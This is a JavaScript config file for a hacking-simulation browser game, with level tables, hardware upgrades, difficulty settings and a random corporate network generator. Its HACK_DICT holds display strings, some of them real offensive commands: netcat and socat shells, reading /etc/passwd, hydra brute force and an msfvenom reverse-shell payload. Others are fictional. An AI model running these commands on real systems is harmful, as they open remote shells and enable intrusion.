// src/data/gameConfig.js

export const XP_TABLE = Array.from({ length: 50 }, (_, i) => {
    if (i === 0) return 0;
    return Math.floor(1000 * Math.pow(i, 1.5));
});

export const HACK_DICT = {
  'Script Kiddie': ["nmap -sS -A target.com", "hydra -l admin -P pass.txt ssh://target", "sqlmap -u target.com/id=1 --dbs", "nc -e /bin/sh 10.0.0.1 4444", "whoami", "ls -la /root", "cat /etc/passwd", "ping -c 4 127.0.0.1"],
  'Competent': ["msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.1", "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", "SELECT group_concat(username,0x3a,password) FROM users", "find / -perm -u=s -type f 2>/dev/null", "tcpdump -i eth0 -w capture.pcap"],
  'Dangerous': ["0x41414141_BUFFER_OVERFLOW_EXPLOIT_EIP", "AES_256_CBC.decrypt(iv_data, secret_key)", "LD_PRELOAD=/tmp/lib.so ./vulnerable_binary", "iptables -I INPUT -s 10.0.0.5 -j ACCEPT", "socat TCP4-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh"],
  'Elite': ["SYSTEM_CALL_EXECVE(0x08048000, ['/bin/sh'], NULL)", "kernel_exploit_dirty_cow_v2 --inject-payload", "k_mem_write(0xFFFFFFFFFFFFFFFF, 0x90909090)", "SHADOW_BROKERS_ETERNALBLUE_MS17_010", "xchg %rax, %rsp; ret; // STACK PIVOT"],
  'Legendary': ["GLOBAL_NSA_PRISM_BACKDOOR_BYPASS(LVL_5)", "CORE_DUMP_0xFFFFFFFF_KERNEL_PANIC_INIT", "QUANTUM_CRYPTO_BREAK_RSA_4096(BIT_FLIP)", "ZERO_DAY_REMOTE_KERNEL_MEMORY_LEAK", "ORBITAL_STRIKE_FIREWALL_DESTRUCTION"]
};

export const HARDWARE_CATALOG = {
  cpu: [
    { level: 1, name: 'Pentium Legacy', cost: 0, reqLvl: 1, heat: 1, desc: 'Suitable for text editing.' },
    { level: 2, name: 'Core i3 Mobile', cost: 4500, reqLvl: 3, heat: 2, desc: 'Unlocks Competent targets.' },
    { level: 3, name: 'Ryzen Threadripper', cost: 15000, reqLvl: 8, heat: 3, desc: 'Unlocks Dangerous targets.' },
    { level: 4, name: 'Xeon Server Rack', cost: 65000, reqLvl: 15, heat: 4, desc: 'Unlocks Elite targets.' },
    { level: 5, name: 'Quantum Chipset', cost: 250000, reqLvl: 25, heat: 5, desc: 'Unlocks Legendary targets.' },
  ],
  ram: [
    { level: 1, name: '2GB DDR2', cost: 0, reqLvl: 1, bonus: 0, desc: 'Bare minimum.' },
    { level: 2, name: '8GB DDR4', cost: 3000, reqLvl: 3, bonus: 2, desc: '+2s Hack Time.' },
    { level: 3, name: '32GB Gaming Kit', cost: 12000, reqLvl: 7, bonus: 5, desc: '+5s Hack Time.' },
  ],
  cooling: [
    { level: 1, name: 'Stock Fan', cost: 0, reqLvl: 1, cap: 1, desc: 'Loud and inefficient.' },
    { level: 2, name: 'Copper Heatpipes', cost: 3500, reqLvl: 4, cap: 2, desc: 'Cooling Capacity: 2' },
  ],
  network: [
    { level: 1, name: 'Dial-Up Modem', cost: 0, reqLvl: 1, speed: 6000, desc: 'Painfully slow scanning.' },
    { level: 2, name: 'DSL Broadband', cost: 6000, reqLvl: 5, speed: 4000, desc: 'Standard speed.' },
    { level: 3, name: 'Fiber Optic Gigabit', cost: 25000, reqLvl: 12, speed: 2000, desc: 'Fast scanning.' },
  ],
  gpu: [
    { level: 0, name: 'Integrated Graphics', cost: 0, reqLvl: 1, income: 0, desc: 'No passive income.' },
    { level: 1, name: 'GTX 1060 (Used)', cost: 5000, reqLvl: 4, income: 2, desc: '$2 / sec mining.' },
    { level: 2, name: 'RTX 3080 Ti', cost: 20000, reqLvl: 10, income: 10, desc: '$10 / sec mining.' },
  ]
};

export const SOFTWARE_CATALOG = [
    { id: 'wiper_basic', name: 'Log Cleaner v1', cost: 2000, desc: 'Reduces Trace by 25%.', type: 'consumable', effect: 'trace_down_30' },
    { id: 'wiper_pro', name: 'Military Grade Wiper', cost: 8000, desc: 'Reduces Trace by 60%.', type: 'consumable', effect: 'trace_down_60' }
];

export const DIFFICULTY_CONFIG = {
  'Script Kiddie': { color: 'text-emerald-400', time: 30, steps: 4, reqCpu: 1, xp: 80 },
  'Competent': { color: 'text-blue-400', time: 57, steps: 4, reqCpu: 2, xp: 250 },
  'Dangerous': { color: 'text-yellow-400', time: 75, steps: 6, reqCpu: 3, xp: 700 },
  'Elite': { color: 'text-orange-500', time: 95, steps: 9, reqCpu: 4, xp: 2000 },
  'Legendary': { color: 'text-purple-400', time: 112, steps: 12, reqCpu: 5, xp: 6000 }
};

// --- NOUVELLE LOGIQUE DE GÉNÉRATION DE RÉSEAU ---
export const generateNetworkMap = (playerLvl = 1) => {
    const nodes = [];
    const corps = ["Arasaka", "Militech", "Weyland", "Tyrell", "Cyberdyne", "Umbrella"];
    const targetCorp = corps[Math.floor(Math.random() * corps.length)];

    // Couches du réseau
    const layers = [
        { id: 0, diff: 'Script Kiddie', count: 3, type: 'WEB', label: 'Public Webserver' },
        { id: 1, diff: 'Competent', count: 2, type: 'DB', label: 'Corporate Database' },
        { id: 2, diff: 'Dangerous', count: 2, type: 'INFRA', label: 'Internal Network' },
        { id: 3, diff: 'Elite', count: 1, type: 'CORE', label: 'Mainframe Core' }
    ];

    // On ajoute un niveau de difficulté "Legendary" si le joueur est haut niveau
    if (playerLvl >= 10) {
        layers.push({ id: 4, diff: 'Legendary', count: 1, type: 'BOSS', label: 'Neural Uplink' });
    }

    layers.forEach(layer => {
        for (let i = 0; i < layer.count; i++) {
            const config = DIFFICULTY_CONFIG[layer.diff];
            nodes.push({
                id: `node_${layer.id}_${i}`,
                layer: layer.id,
                name: `${targetCorp}_${layer.type}_${i + 1}`,
                ip: `${10 + layer.id}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.X`,
                difficulty: layer.diff,
                reqCpu: config.reqCpu,
                budget: Math.floor(config.xp * 2.5 + (Math.random() * 500)),
                xp: config.xp,
                status: layer.id === 0 ? 'available' : 'locked', // Layer 0 est débloqué par défaut
                type: layer.type
            });
        }
    });

    return nodes;
};

export const GAME_VERSION = "v0.7.0 (Network Nodes Update)";
export const GITHUB_URL = "https://github.com/guilyandeurv/io.rootdev";